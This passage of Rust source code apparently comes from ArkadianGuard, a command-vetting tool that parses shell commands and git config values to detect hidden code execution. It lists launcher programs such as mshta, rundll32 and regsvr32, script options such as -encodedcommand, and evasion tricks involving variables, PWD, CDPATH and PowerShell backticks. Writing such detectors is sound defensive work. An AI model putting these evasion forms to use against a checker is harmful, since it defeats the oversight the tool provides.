        || holds_a_literal_working_folder(text))
}

fn working_folder_as_top(value: &str) -> String {
    replace_working_folder(value, true)
}

fn replace_working_folder(value: &str, as_top: bool) -> String {
    if !holds_any(value, &['$', '`', '(', '%']) && !value.contains("~+") {
        return value.to_owned();
    }
    let mut out = String::with_capacity(value.len());
    let mut scan = WorkingFolderScan::default();
    let mut at = 0;
    let mut starts_word = true;
    while let Some(c) = value[at..].chars().next() {
        if matches!(c, '$' | '`' | '~' | '"' | '\'' | '(' | '%')
            && let Some((used, slashes)) =
                working_folder_length(value, at, starts_word, as_top, &mut scan)
            && (as_top || slashes > 0)
        {
            if as_top {
                out.push_str("./");
                starts_word = false;
            }
            at += used + slashes;
            continue;
        }
        out.push(c);
        starts_word = ends_a_piece(c);
        at += c.len_utf8();
    }
    out
}

fn starts_absolute(text: &str) -> bool {
    let bytes = text.as_bytes();
    text.starts_with(['/', '\\', '~'])
        || (bytes.len() >= 2 && bytes[0].is_ascii_alphabetic() && bytes[1] == b':')
}

fn value_pieces(value: &str) -> Vec<String> {
    let stripped = without_working_folder(value);
    let mut out: Vec<String> = Vec::new();
    let mut seen = std::collections::HashSet::new();
    pieces_into(&stripped, &mut out, &mut seen);
    if stripped != value {
        pieces_into(value, &mut out, &mut seen);
    }
    out
}

fn pieces_into(value: &str, out: &mut Vec<String>, seen: &mut std::collections::HashSet<String>) {
    let mut piece = String::new();
    let mut quote: Option<char> = None;
    let mut chars = value.chars().peekable();
    let mut end = |piece: &mut String, out: &mut Vec<String>| {
        let found = piece.trim();
        if !found.is_empty() && seen.insert(found.to_owned()) {
            out.push(found.to_owned());
        }
        piece.clear();
    };
    while let Some(c) = chars.next() {
        let (c, escaped) = if c == '\\' {
            while chars.next_if_eq(&'\\').is_some() {}
            match chars.next_if(|n| ends_a_piece(*n)) {
                Some(n) => (n, true),
                None => {
                    if chars.peek().is_some() {
                        piece.push('\\');
                    }
                    continue;
                }
            }
        } else {
            (c, false)
        };
        if !escaped && quote.is_none() && matches!(c, '"' | '\'') {
            end(&mut piece, out);
            quote = Some(c);
            continue;
        }
        if !escaped && quote == Some(c) {
            end(&mut piece, out);
            quote = None;
            continue;
        }
        if !ends_a_piece(c) {
            piece.push(c);
            continue;
        }
        let glued =
            (escaped || (quote.is_some() && c == ' ')) && starts_absolute(piece.trim_start());
        if glued {
            piece.push(c);
        } else {
            end(&mut piece, out);
        }
    }
    end(&mut piece, out);
}

fn word_count(value: &str) -> usize {
    let mut count = 0;
    let mut inside = false;
    for c in value.chars() {
        let part = !ends_a_piece(c);
        if part && !inside {
            count += 1;
        }
        inside = part;
    }
    count
}

fn names_the_top(piece: &str) -> bool {
    piece.chars().all(|c| matches!(c, '.' | '/' | '\\'))
}

fn names_in(top: &Path, limit: usize) -> Option<TopNames> {
    let mut names: TopNames = std::collections::HashMap::new();
    let Ok(entries) = std::fs::read_dir(top) else {
        return Some(names);
    };
    let mut kept = 0usize;
    let most_kept = limit.saturating_mul(STEMS_PER_NAME);
    for (count, entry) in entries.flatten().enumerate() {
        if count >= limit {
            return None;
        }
        let name = entry.file_name().to_string_lossy().to_ascii_lowercase();
        let path = entry.path();
        let stem_ends = name
            .char_indices()
            .filter(|(at, c)| *c == '.' && *at > 0)
            .map(|(at, _)| at)
            .chain(std::iter::once(name.len()));
        for end in stem_ends {
            kept += 1;
            if kept > most_kept {
                return None;
            }
            names
                .entry(name[..end].to_owned())
                .or_default()
                .push(path.clone());
        }
    }
    Some(names)
}

fn looks_like_path(word: &str, first: bool) -> bool {
    let bytes = word.as_bytes();
    let drive = bytes.len() >= 2 && bytes[0].is_ascii_alphabetic() && bytes[1] == b':';
    word.contains(['/', '\\'])
        || word.starts_with(['.', '~'])
        || drive
        || (!first
            && word
                .rfind('.')
                .is_some_and(|dot| dot > 0 && dot + 1 < word.len()))
}

const SCRIPT_OPTIONS: &[&str] = &[
    "-c",
    "/c",
    "/k",
    "/r",
    "-e",
    "--eval",
    "-command",
    "-encodedcommand",
    "-ec",
    "--command",
];

fn no_shell_setting(k: &crate::project_git::ConfigKey) -> bool {
    let s = k.section.as_str();
    let key = k.key.as_str();
    (s == "gpg" && key == "program")
        || (s == "gpg" && k.sub && key == "program")
        || (s == "core" && key == "askpass")
        || (matches!(s, "difftool" | "mergetool" | "browser" | "man") && key == "path")
}

const QUIET_PROGRAMS: &[&str] = &[
    "git",
    "git-lfs",
    "git-upload-pack",
    "git-receive-pack",
    "ssh",
    "ssh-add",
    "ssh-keygen",
    "plink",
    "tortoiseplink",
    "gpg",
    "gpg2",
    "gpgsm",
    "manager",
    "manager-core",
    "wincred",
    "store",
    "cache",
    "osxkeychain",
    "libsecret",
    "cat",
    "less",
    "more",
    "astextplain",
    "gh",
];

const SUBCOMMAND_PROGRAMS: &[&str] = &["git", "git-lfs"];

const GIT_OPTIONS_WITH_VALUE: &[&str] = &[
    "-C",
    "--git-dir",
    "--work-tree",
    "--namespace",
    "--super-prefix",
    "--config-env",
    "--attr-source",
];

const ENV_SHORT_WITH_VALUE: &[char] = &['u', 'C', 'S', 'a', 'P', 'L'];

const ENV_LONG_WITH_VALUE: &[&str] = &["unset", "chdir", "split-string", "argv0"];

enum EnvNext {
    At(usize),
    Split(Vec<(String, bool)>),
}

fn env_split(value: &str, rest: &[(String, bool)]) -> EnvNext {
    let mut tokens = vec![("env".to_owned(), false)];
    tokens.extend(value_tokens(value, true));
    tokens.extend_from_slice(rest);
    EnvNext::Split(tokens)
}

fn env_next(tokens: &[(String, bool)]) -> Option<EnvNext> {
    let mut at = 1;
    while let Some((token, _)) = tokens.get(at) {
        at += 1;
        if token == "--" {
            return (at < tokens.len()).then_some(EnvNext::At(at));
        }
        if let Some(long) = token.strip_prefix("--") {
            let (name, glued) = match long.split_once('=') {
                Some((name, value)) => (name, Some(value.to_owned())),
                None => (long, None),
            };
            let Some(option) = ENV_LONG_WITH_VALUE
                .iter()
                .find(|o| !name.is_empty() && o.starts_with(name))
            else {
                continue;
            };
            let value = match glued {
                Some(value) => value,
                None => {
                    at += 1;
                    tokens.get(at - 1)?.0.clone()
                }
            };
            if *option == "split-string" {
                return Some(env_split(&value, &tokens[at..]));
            }
            continue;
        }
        if let Some(flags) = token.strip_prefix('-') {
            for (i, flag) in flags.char_indices() {
                if !ENV_SHORT_WITH_VALUE.contains(&flag) {
                    continue;
                }
                let glued = &flags[i + flag.len_utf8()..];
                let value = if glued.is_empty() {
                    at += 1;
                    tokens.get(at - 1)?.0.clone()
                } else {
                    glued.to_owned()
                };
                if flag == 'S' {
                    return Some(env_split(&value, &tokens[at..]));
                }
                break;
            }
            continue;
        }
        if token.contains('=') {
            continue;
        }
        return Some(EnvNext::At(at - 1));
    }
    None
}

fn is_env(token: &str) -> bool {
    let program = token.trim_start_matches('!');
    plain_program(program.rsplit(['/', '\\']).next().unwrap_or_default()) == "env"
}

fn env_command(tokens: &[(String, bool)]) -> (Option<Vec<(String, bool)>>, bool) {
    let mut list: Option<Vec<(String, bool)>> = None;
    let mut start = 0;
    let mut split = false;
    loop {
        let current = list.as_deref().unwrap_or(tokens);
        match current.get(start) {
            Some((program, _)) if is_env(program) || is_wrapper(program) => {}
            Some(_) if start > 0 || split => return (Some(current[start..].to_vec()), split),
            _ => return (None, split),
        }
        let next = if is_env(&current[start].0) {
            env_next(&current[start..])
        } else {
            wrapper_next(&current[start..]).map(EnvNext::At)
        };
        match next {
            Some(EnvNext::At(at)) => start += at,
            Some(EnvNext::Split(next)) => {
                list = Some(next);
                start = 0;
                split = true;
            }
            None => return (None, split),
        }
    }
}

fn splits_by_env(tokens: &[(String, bool)]) -> Vec<Vec<(String, bool)>> {
    let mut out = Vec::new();
    for (at, option) in tokens.iter().enumerate() {
        let short = || {
            option
                .0
                .strip_prefix('-')
                .is_some_and(|flags| !flags.starts_with('-') && flags.contains('S'))
        };
        if !(option.0.starts_with("--s") || short()) {
            continue;
        }
        let mut words = vec![("env".to_owned(), false), option.clone()];
        words.extend(tokens.get(at + 1).cloned());
        if let Some(EnvNext::Split(split)) = env_next(&words) {
            out.push(split);
        }
    }
    out
}

const LAUNCHERS: &[&str] = &[
    "sh",
    "bash",
    "zsh",
    "dash",
    "ksh",
    "csh",
    "tcsh",
    "fish",
    "busybox",
    "env",
    "git-bash",
    "pwsh",
    "powershell",
    "powershell_ise",
    "cmd",
    "wsl",
    "start",
    "python",
    "pythonw",
    "py",
    "pyw",
    "node",
    "nodejs",
    "deno",
    "bun",
    "npx",
    "npm",
    "pnpm",
    "pnpx",
    "yarn",
    "corepack",
    "make",
    "gmake",
    "nmake",
    "mingw32-make",
    "cargo",
    "rustup",
    "uv",
    "uvx",
    "pip",
    "pipx",
    "poetry",
    "pdm",
    "hatch",
    "conda",
    "ruby",
    "irb",
    "bundle",
    "rake",
    "gem",
    "perl",
    "php",
    "java",
    "javaw",
    "dotnet",
    "go",
    "gradle",
    "gradlew",
    "mvn",
    "mvnw",
    "ant",
    "lua",
    "luajit",
    "tclsh",
    "wish",
    "julia",
    "rscript",
    "r",
    "wscript",
    "cscript",
    "mshta",
    "rundll32",
    "rundll",
    "regsvr32",
    "regsvr",
    "msiexec",
    "forfiles",
    "conhost",
    "explorer",
    "awk",
    "gawk",
    "sed",
    "xargs",
    "find",
    "just",
    "task",
    "invoke",
    "nox",
    "tox",
    "pytest",
    "pypy",
    "ninja",
    "msbuild",
    "gulp",
    "grunt",
    "prettier",
    "eslint",
];

fn plain_program(name: &str) -> String {
    let mut lower = name.to_ascii_lowercase();
    if !lower.contains('.') && !lower.ends_with(|c: char| c.is_ascii_digit() || c == '-') {
        return lower;
    }
    if let Some(ext) = [".exe", ".com", ".cmd", ".bat"]
        .iter()
        .find(|ext| lower.ends_with(**ext))
    {
        lower.truncate(lower.len() - ext.len());
    }
    lower
        .trim_end_matches(|c: char| c.is_ascii_digit() || c == '.' || c == '-')
        .to_owned()
}

fn is_launcher(file_name: &str) -> bool {
    let name = file_name.trim_end_matches(['.', ' ']).to_ascii_lowercase();
    let stem = [".exe", ".com", ".cmd", ".bat"]
        .iter()
        .find_map(|ext| name.strip_suffix(ext))
        .unwrap_or(&name);
    LAUNCHERS.contains(&stem) || LAUNCHERS.contains(&plain_program(file_name).as_str())
}

const GIT_LFS_SUBCOMMANDS: &[&str] = &[
    "checkout",
    "clean",
    "clone",
    "dedup",
    "env",
    "ext",
    "fetch",
    "filter-process",
    "fsck",
    "install",
    "lock",
    "locks",
    "logs",
    "ls-files",
    "merge-driver",
    "migrate",
    "pointer",
    "post-checkout",
    "post-commit",
    "post-merge",
    "pre-push",
    "prune",
    "pull",
    "push",
    "smudge",
    "standalone-file",
    "status",
    "track",
    "uninstall",
    "unlock",
    "untrack",
    "update",
    "version",
];

fn known_subcommand(program: &str, word: &str, aliases: &[String]) -> bool {
    let sub = word.to_ascii_lowercase();
    if word.starts_with('-') || word.contains('=') || aliases.contains(&sub) {
        return false;
    }
    if program == "git-lfs" {
        GIT_LFS_SUBCOMMANDS.contains(&sub.as_str())
    } else {
        crate::agent_policy::GIT_BUILTINS.contains(&sub.as_str())
    }
}

fn is_boolean(value: &str) -> bool {
    matches!(
        value.trim().to_ascii_lowercase().as_str(),
        "" | "true" | "false" | "yes" | "no" | "on" | "off" | "1" | "0"
    )
}

fn names_a_command(k: &crate::project_git::ConfigKey, value: &str) -> bool {
    let commands = match k.section.as_str() {
        "protocol" | "trace2" => false,
        "lfs" => matches!(k.key.as_str(), "path" | "clean" | "smudge"),
        _ => true,
    };
    commands && !is_boolean(value)
}

fn program_stays_outside(
    program: &str,
    top: &Path,
    root_key: &str,
    disk: &mut DiskLookups,
) -> bool {
    let program = program.trim_start_matches('!');
    if program.is_empty() || program.contains('%') {
        return false;
    }
    let bytes = program.as_bytes();
    let drive = bytes.len() >= 2 && bytes[0].is_ascii_alphabetic() && bytes[1] == b':';
    let absolute = drive
        || program.starts_with(['/', '\\'])
        || program.starts_with("~/")
        || program.starts_with("~\\");
    if absolute {
        return git_places(top, program).into_iter().all(|place| {
            let name = place
                .file_name()
                .map(|n| n.to_string_lossy().into_owned())
                .unwrap_or_default();
            let real = disk.real_path(&place);
            !plain_program(&name).is_empty()
                && !is_launcher(&name)
                && !disk.spent
                && !within(root_key, &path_key(&real))
        });
    }
    if program.contains(['/', '\\']) || program.starts_with('.') {
        return false;
    }
    let name = program.to_ascii_lowercase();
    let name = name.strip_suffix(".exe").unwrap_or(&name);
    QUIET_PROGRAMS.contains(&name) || name.starts_with("git-credential-")
}

#[derive(Clone, Copy, PartialEq, Eq)]
enum SettingUse {
    Always,
    Editor,
    Pager,
}

fn setting_use(name: &str, section: &str) -> SettingUse {
    match name {
        "core.editor" | "sequence.editor" | "interactive.difffilter" => SettingUse::Editor,
        "core.pager" => SettingUse::Pager,
        _ if section == "pager" => SettingUse::Pager,
        _ => SettingUse::Always,
    }
}

struct SettingValue<'a> {
    name: String,
    value: &'a str,
    no_shell: bool,
    command: bool,
    used: SettingUse,
    depth: usize,
}

#[derive(Clone, Copy)]
struct WordsOf<'a> {
    setting: &'a SettingValue<'a>,
    top: &'a Path,
    root_key: &'a str,
    aliases: &'a [String],
    shown: &'a str,
    what: &'a str,
}

const MAX_NESTED_SETTINGS: usize = 8;

fn command_line_key(name: &str, value: &str) -> Option<crate::project_git::ConfigKey> {
    let (section, rest) = name.split_once('.')?;
    let (sub, key) = match rest.rsplit_once('.') {
        Some((_, key)) => (true, key),
        None => (false, rest),
    };
    if section.is_empty() || key.is_empty() {
        return None;
    }
    Some(crate::project_git::ConfigKey {
        section: section.to_ascii_lowercase(),
        sub,
        key: key.to_ascii_lowercase(),
        elsewhere: false,
        value: Some(value.to_owned()),
    })
}

#[derive(Default)]
struct GitCode {
    places: Vec<(PathBuf, String)>,
    bare_places: Vec<(PathBuf, String)>,
    hooks: Option<PathBuf>,
    unsure: Option<String>,
    editor_unsure: Option<String>,
    pager_unsure: Option<String>,
    help_runs: bool,
    words_read: usize,
    every_word_places: usize,
    folders_named: std::collections::HashSet<PathBuf>,
    folder_words_read: std::collections::HashSet<(PathBuf, String)>,
    too_many: Option<String>,
    bare_too_many: Option<String>,
    bare_overflow: std::collections::HashMap<PathBuf, String>,
    unchecked: Option<String>,
    quoted_tilde: bool,
    disk: DiskLookups,
    cdpath: bool,
    names_cmd: bool,
    patterns_judged: bool,
    script_reads: ScriptReads,
    git_dirs: Vec<PathBuf>,
}

fn splits_again(text: &str) -> bool {
    text.contains(|c: char| {
        c.is_whitespace()
            || c.is_control()
            || matches!(
                c,
                '\'' | '"' | '\\' | '$' | '`' | ';' | '|' | '&' | '<' | '>' | '(' | ')' | '{' | '}'
            )
    })
}

const SHELL_SEPARATORS: [char; 12] = [';', '|', '&', '(', ')', '{', '}', '<', '>', '`', '\n', '\r'];

const FOLDER_CHANGERS: &[&str] = &[
    "cd",
    "pushd",
    "chdir",
    "set-location",
    "sl",
    "push-location",
];

const SHELLS_WITH_SCRIPT_OPTION: &[&str] = &[
    "sh", "bash", "dash", "zsh", "ksh", "ash", "mksh", "csh", "tcsh", "yash", "posh", "fish",
];

const POWERSHELL_NAMES: &[&str] = &["pwsh", "powershell", "powershell_ise"];

const FOLDER_LONG_OPTIONS: &[&str] = &["work-tree", "prefix", "cwd", "working-directory", "build"];

const OTHER_SHELL_NAMES: &[&str] = &["cmd", "busybox", "wsl", "git-bash"];

fn is_shell_name(base: &str) -> bool {
    SHELLS_WITH_SCRIPT_OPTION.contains(&base)
        || POWERSHELL_NAMES.contains(&base)
        || OTHER_SHELL_NAMES.contains(&base)
}

const SHELL_WORD_ENDS: &[char] = &[
    '\'', '"', ';', '|', '&', '(', ')', '{', '}', '<', '>', '`', '=', ',',
];

fn names_a_shell(text: &str) -> bool {
    text.split(|c: char| c.is_whitespace() || SHELL_WORD_ENDS.contains(&c))
        .any(|word| is_shell_name(&base_program(word.trim_start_matches(['!', '@']))))
}

fn without_powershell_ticks(text: &str) -> Option<String> {
    text.contains('`').then(|| {
        let mut out = String::with_capacity(text.len());
        let mut chars = text.chars();
        while let Some(c) = chars.next() {
            if c == '`' {
                if let Some(next) = chars.next() {
                    out.push(next);
                }
            } else {
                out.push(c);
            }
        }
        out
    })
}

const CMD_WORD_SEPARATORS: &[char] = &[',', ';', '=', '\u{b}', '\u{c}'];

fn with_cmd_separators_as_spaces(text: &str) -> Option<String> {
    if !holds_any(text, CMD_WORD_SEPARATORS) {
        return None;
    }
    let mut out = String::with_capacity(text.len());
    let mut word_start = true;
    let mut keeps_equals = false;
    for c in text.chars() {
        if word_start && !matches!(c, '"' | '\'' | '(' | '@') {
            keeps_equals = matches!(c, '$' | '-');
            word_start = false;
        }
        let separates = CMD_WORD_SEPARATORS.contains(&c) && !(c == '=' && keeps_equals);
        if c.is_whitespace() || separates {
            out.push(' ');
            word_start = true;
        } else {
            out.push(c);
        }
    }
    Some(out)
}

fn names_add_type(texts: &[String]) -> bool {
    texts
        .iter()
        .any(|text| without_quoting(text).contains(ADD_TYPE))
}

fn read_with_cmd_separators(texts: &[String]) -> std::collections::HashSet<String> {
    let written = texts.first();
    let adds_types = names_add_type(texts);
    texts
        .iter()
        .filter(|_| adds_types)
        .filter_map(|text| with_cmd_separators_as_spaces(text))
        .filter(|spaced| Some(spaced) != written)
        .collect()
}

fn read_without_ticks(texts: &[String]) -> std::collections::HashSet<String> {
    let written = texts.first();
    let quotes = texts.iter().any(|text| text.contains("`\"")) && names_add_type(texts);
    texts
        .iter()
        .filter(|_| quotes)
        .filter_map(|text| without_powershell_ticks(text))
        .flat_map(|bare| {
            with_cmd_separators_as_spaces(&bare)
                .into_iter()
                .chain([bare])
        })
        .filter(|bare| Some(bare) != written)
        .collect()
}

const PRINTF_SPACES: &[&str] = &["\\n", "\\t", "\\r", "\\v", "\\f"];

fn without_printf_spaces(text: &str) -> Option<String> {
    PRINTF_SPACES
        .iter()
        .any(|escape| text.contains(escape))
        .then(|| {
            PRINTF_SPACES
                .iter()
                .fold(text.to_owned(), |out, escape| out.replace(escape, " "))
        })
}

fn readings_of(text: &str) -> Vec<String> {
    let changes: [fn(&str) -> Option<String>; 6] = [
        with_plain_dashes,
        |text| text.contains('^').then(|| without_carets(text)),
        |text| Some(without_working_folder(text)),
        without_powershell_ticks,
        with_cmd_separators_as_spaces,
        without_printf_spaces,
    ];
    let mut out = vec![text.to_owned()];
    for change in changes {
        for at in 0..out.len() {
            if let Some(changed) = change(&out[at])
                && !out.contains(&changed)
            {
                out.push(changed);
            }
        }
    }
    out
}

#[derive(Default, Clone)]
struct CommandWord {
    text: String,
    raw: String,
    exact: String,
    last_escape: Option<usize>,
    separator: bool,
    dollar_quoted: bool,
    dollar_escapes: bool,
    glued: bool,
}

impl CommandWord {
    fn push_plain(&mut self, c: char) {
        self.text.push(c);
        self.raw.push(c);
        self.exact.push(c);
    }

    fn push_literal(&mut self, c: char) {
        let quiet = if matches!(c, '$' | '`' | '(' | ')' | '*' | '?' | '[' | '{' | '}') {
            '_'
        } else {
            c
        };
        self.text.push(quiet);
        self.raw.push(c);
        self.exact.push(c);
    }

    fn push_escaped(&mut self, c: char) {
        self.last_escape = Some(self.raw.len());
        self.push_literal(c);
    }

    fn windows_base(&self) -> Option<String> {
        let escaped_at = self.last_escape?;
        let after_separator = self.raw.rfind(['/', '\\']).map_or(0, |at| at + 1);
        let file = &self.raw[escaped_at.max(after_separator)..];
        (file.starts_with(|c: char| c.is_ascii_alphabetic()) && !file.contains(char::is_whitespace))
            .then(|| plain_program(file))
    }

    fn push_substitution(&mut self, c: char, chars: &mut std::iter::Peekable<std::str::Chars>) {
        self.push_plain(c);
        if c == '`' {
            for next in chars.by_ref() {
                self.push_plain(next);
                if next == '`' {
                    return;
                }
            }
            return;
        }
        let (open, close) = match chars.peek() {
            Some('(') => ('(', ')'),
            Some('{') => ('{', '}'),
            _ => return,
        };
        let mut depth = 0usize;
        for next in chars.by_ref() {
            self.push_plain(next);
            if next == open {
                depth += 1;
            } else if next == close {
                depth -= 1;
                if depth == 0 {
                    return;
                }
            }
        }
    }
}

fn is_command_separator(c: char) -> bool {
    matches!(
        c,
        ';' | '|' | '&' | '<' | '>' | '(' | ')' | '{' | '}' | '\n' | '\r'
    )
}

fn command_words(text: &str) -> Vec<CommandWord> {
    let mut out = Vec::new();
    let mut word = CommandWord::default();
    let mut quoted = false;
    let mut quote: Option<char> = None;
    let mut spaced = true;
    let mut chars = text.chars().peekable();
    while let Some(c) = chars.next() {
        match quote {
            Some('\'') if c == '\'' => quote = None,
            Some('\'') => {
                word.dollar_escapes |=
                    word.dollar_quoted && c == '\\' && !dollar_escape_is_a_space(chars.clone());
                word.push_literal(c);
            }
            Some(_) if c == '"' => quote = None,
            Some(_) if c == '\\' => {
                if let Some(next) = chars.next() {
                    if !escaped_in_double_quotes(next) {
                        word.exact.push(c);
                    }
                    word.push_escaped(next);
                }
            }
            Some(_) if matches!(c, '$' | '`') => word.push_substitution(c, &mut chars),
            Some(_) => word.push_literal(c),
            None if matches!(c, '\'' | '"') => {
                quote = Some(c);
                quoted = true;
            }
            None if c == '\\' => {
                if let Some(next) = chars.next() {
                    word.push_escaped(next);
                }
            }
            None if c == '$' && matches!(chars.peek(), Some('\'' | '"')) => {
                word.dollar_quoted = true;
                word.dollar_escapes |= chars.peek() == Some(&'"');
                word.push_plain(c);
            }
            None if matches!(c, '$' | '`') => word.push_substitution(c, &mut chars),
            None if c.is_whitespace() || is_command_separator(c) => {
                if std::mem::take(&mut quoted) || !word.text.is_empty() {
                    word.glued = !std::mem::take(&mut spaced);
                    out.push(std::mem::take(&mut word));
                }
                if c.is_whitespace() {
                    spaced = true;
                }
                if is_command_separator(c) {
                    let mut sign = c.to_string();
                    while let Some(next) = chars.next_if_eq(&c) {
                        sign.push(next);
                    }
                    out.push(CommandWord {
                        raw: sign.clone(),
                        text: sign,
                        separator: true,
                        glued: !std::mem::replace(&mut spaced, c.is_whitespace()),
                        ..CommandWord::default()
                    });
                }
            }
            None => word.push_plain(c),
        }
    }
    if quoted || !word.text.is_empty() {
        word.glued = !spaced;
        out.push(word);
    }
    out
}

const COMMAND_PREFIXES: &[&str] = &[
    "then", "do", "else", "elif", "if", "while", "until", "time", "command", "builtin", "exec",
    "eval", "nice", "nohup", "env", "sudo", "xargs", "setsid", "stdbuf", "timeout", "winpty",
    "start", "call", "noglob",
];

const UNREADABLE_FOLDER_SIGNS: &[char] = &['$', '`', '(', ')', '%', '*', '?', '[', '{'];

const UNREADABLE_PWD: &str =
    "changes the working folder with a ${PWD…} form that ArkadianGuard does not read";
const UNREADABLE_PROGRAM: &str =
    "runs a command whose name comes from a variable or a substitution";
const UNREADABLE_PATH: &str = "builds a path from the output of a command";
const UNREADABLE_FOLDER: &str = "changes into a folder whose name cannot be read";
const UNREADABLE_ENCODED: &str = "runs an encoded PowerShell command";
const UNREADABLE_INPUT: &str = "feeds a program from a file or a stream that cannot be read";
const UNREADABLE_ESCAPES: &str = "pipes text with escapes into a shell";

fn has_substitution(word: &str) -> bool {
    word.contains("$(") || word.contains('`')
}

fn path_beside_substitution(word: &str) -> bool {
    has_substitution(word)
        && [
            ")/", ")\\", "`/", "`\\", "/$(", "\\$(", "/`", "\\`", "/${", "\\${",
        ]
        .iter()
        .any(|joint| word.contains(joint))
}

const UNREADABLE_VARIABLE: &str =
    "names a program, a path or a folder through a variable that ArkadianGuard does not read";
const UNREADABLE_CDPATH: &str = "uses CDPATH, which changes the folder cd goes to";

const KNOWN_SH_VARIABLES: &[&str] = &["HOME", "GIT_DIR", "USERPROFILE"];

const KNOWN_ENV_VARIABLES: &[&str] = &["HOME", "USERPROFILE"];

const KNOWN_CMD_VARIABLES: &[&str] = &["USERPROFILE"];

struct VariableUse {
    start: usize,
    end: usize,
    known_name: bool,
}

fn sh_variable_end(word: &str, at: usize) -> Option<(usize, bool)> {
    let bytes = word.as_bytes();
    let next = *bytes.get(at + 1)?;
    if next == b'(' {
        return None;
    }
    if next == b'{' {
        let close = word[at + 2..].find('}').map(|end| at + 2 + end);
        let Some(close) = close else {
            return Some((word.len(), false));
        };
        let inner = &word[at + 2..close];
        let known = KNOWN_SH_VARIABLES.contains(&inner)
            || (inner
                .get(.."env:".len())
                .is_some_and(|head| head.eq_ignore_ascii_case("env:"))
                && KNOWN_ENV_VARIABLES
                    .iter()
                    .any(|name| name.eq_ignore_ascii_case(&inner["env:".len()..])));
        return Some((close + 1, known));
    }
    if word
        .get(at + 1..at + 1 + "env:".len())
        .is_some_and(|head| head.eq_ignore_ascii_case("env:"))
    {
        let from = at + 1 + "env:".len();
        let length = word[from..]
            .bytes()
            .take_while(|b| identifier_char(char::from(*b)))
            .count();
        let name = &word[from..from + length];
        let known = KNOWN_ENV_VARIABLES
            .iter()
            .any(|known| known.eq_ignore_ascii_case(name));
        return Some((from + length, known));
    }
    if next.is_ascii_alphabetic() || next == b'_' {
        let length = word[at + 1..]
            .bytes()
            .take_while(|b| identifier_char(char::from(*b)))
            .count();
        let name = &word[at + 1..at + 1 + length];
        return Some((at + 1 + length, KNOWN_SH_VARIABLES.contains(&name)));
    }
    (next.is_ascii_digit() || b"@*#?-$!'\"".contains(&next)).then_some((at + 2, false))
}

fn paired_variable_end(word: &str, at: usize, sign: char) -> Option<usize> {
    let close = word[at + 1..].find(sign).map(|end| at + 1 + end)?;
    let name = &word[at + 1..close];
    (!name.is_empty() && !name.contains(char::is_whitespace)).then_some(close + 1)
}

fn variable_uses(word: &str) -> Vec<VariableUse> {
    let mut out = Vec::new();
    if word == "~-"
        || (word.starts_with("~-")
            && word[2..].starts_with(|c: char| c == '/' || c == '\\' || c.is_ascii_digit()))
    {
        out.push(VariableUse {
            start: 0,
            end: 2,
            known_name: false,
        });
    }
    let mut at = 0;
    while let Some(found) = word[at..].find(['$', '%', '!']) {
        let start = at + found;
        let sign = word[start..].chars().next().unwrap_or_default();
        let used = match sign {
            '$' => sh_variable_end(word, start),
            '%' => paired_variable_end(word, start, '%').map(|end| {
                let name = &word[start + 1..end - 1];
                let known = KNOWN_CMD_VARIABLES
                    .iter()
                    .any(|known| known.eq_ignore_ascii_case(name));
                (end, known)
            }),
            _ => paired_variable_end(word, start, '!').map(|end| (end, false)),
        };
        match used {
            Some((end, known_name)) => {
                out.push(VariableUse {
                    start,
                    end,
                    known_name,
                });
                at = end;
            }
            None => at = start + 1,
        }
    }
    out
}

fn known_variable_use(word: &str, used: &VariableUse) -> bool {
    used.known_name
        && (used.start == 0 || word[..used.start].ends_with('='))
        && (used.end == word.len() || word[used.end..].starts_with(['/', '\\']))
}

fn has_unknown_variable(word: &str) -> bool {
    word.contains(['$', '%', '!', '~'])
        && variable_uses(word)
            .iter()
            .any(|used| !known_variable_use(word, used))
}

fn variable_beside_separator(word: &str) -> bool {
    word.contains(['/', '\\'])
        && variable_uses(word).iter().any(|used| {
            !known_variable_use(word, used)
                && (word[..used.start].ends_with(['/', '\\'])
                    || word[used.end..].starts_with(['/', '\\']))
        })
}

fn home_spelling(word: &str) -> Option<String> {
    let used = variable_uses(word);
    let first = used.first()?;
    if first.start != 0 || !known_variable_use(word, first) {
        return None;
    }
    let name = word[..first.end].to_ascii_lowercase();
    (!name.contains("git_dir")).then(|| format!("~{}", &word[first.end..]))
}

fn git_dir_rest(word: &str) -> Option<&str> {
    let used = variable_uses(word);
    let first = used.first()?;
    (first.start == 0
        && known_variable_use(word, first)
        && word[..first.end].to_ascii_lowercase().contains("git_dir"))
    .then(|| &word[first.end..])
}

const READABLE_FEEDERS: &[&str] = &["echo", "printf", "write-output", "write-host", "echo."];

fn feeds_readable_text(feeder: &str, here_text: bool) -> bool {
    READABLE_FEEDERS.contains(&feeder) || (here_text && feeder == "cat")
}

fn is_assignment(word: &str) -> bool {
    word.split_once('=').is_some_and(|(name, _)| {
        !name.is_empty() && name.trim_start_matches('$').chars().all(identifier_char)
    })
}

fn sets_a_variable(word: &str, next: Option<&CommandWord>) -> bool {
    word.starts_with('$')
        && (is_assignment(word)
            || next.is_some_and(|next| {
                !next.separator
                    && next.text.contains('=')
                    && next
                        .text
                        .starts_with(['=', '+', '-', '*', '/', '%', '?', '.'])
            }))
}

fn folder_unreadable(folder: &str) -> bool {
    folder.contains(UNREADABLE_FOLDER_SIGNS)
}

fn names_the_folder_stack(word: &str) -> bool {
    word == "-"
        || word
            .strip_prefix(['+', '-'])
            .is_some_and(|rest| !rest.is_empty() && rest.bytes().all(|b| b.is_ascii_digit()))
}

fn unescaped_backslash_signs(text: &str) -> bool {
    text.as_bytes().windows(2).any(|pair| {
        pair[0] == b'\\' && pair[1].is_ascii_alphanumeric() && !b"ntrvf".contains(&pair[1])
    })
}

const UNREADABLE_POWERSHELL_OPTION: &str =
    "runs PowerShell with an option that ArkadianGuard does not read";
const UNREADABLE_BUILT_CODE: &str = "runs PowerShell code that is built while it runs";
const UNREADABLE_PROGRAM_NAME: &str = "runs a program by a name that ArkadianGuard does not read";
const UNREADABLE_LOCATION: &str =
    "sets HOME, USERPROFILE, GIT_DIR or CDPATH, which changes where its paths lead";
const UNREADABLE_WORKING_FOLDER: &str =
    "sets PWD or OLDPWD, or replaces pwd, which changes where its paths lead";
const UNREADABLE_CDABLE: &str = "turns on cdable_vars, which lets cd go to a folder in a variable";
const UNREADABLE_SCRIPT_VARIABLE: &str = "sets a variable whose value a shell runs as a script";
const UNREADABLE_TILDE: &str = "uses a ~ form that ArkadianGuard does not read";
const UNREADABLE_INLINE_CODE: &str = "runs code written inline for another language";

const OPTION_DASHES: &[char] = &[
    '\u{2010}', '\u{2011}', '\u{2012}', '\u{2013}', '\u{2014}', '\u{2015}', '\u{2212}',
];

fn with_plain_dashes(text: &str) -> Option<String> {
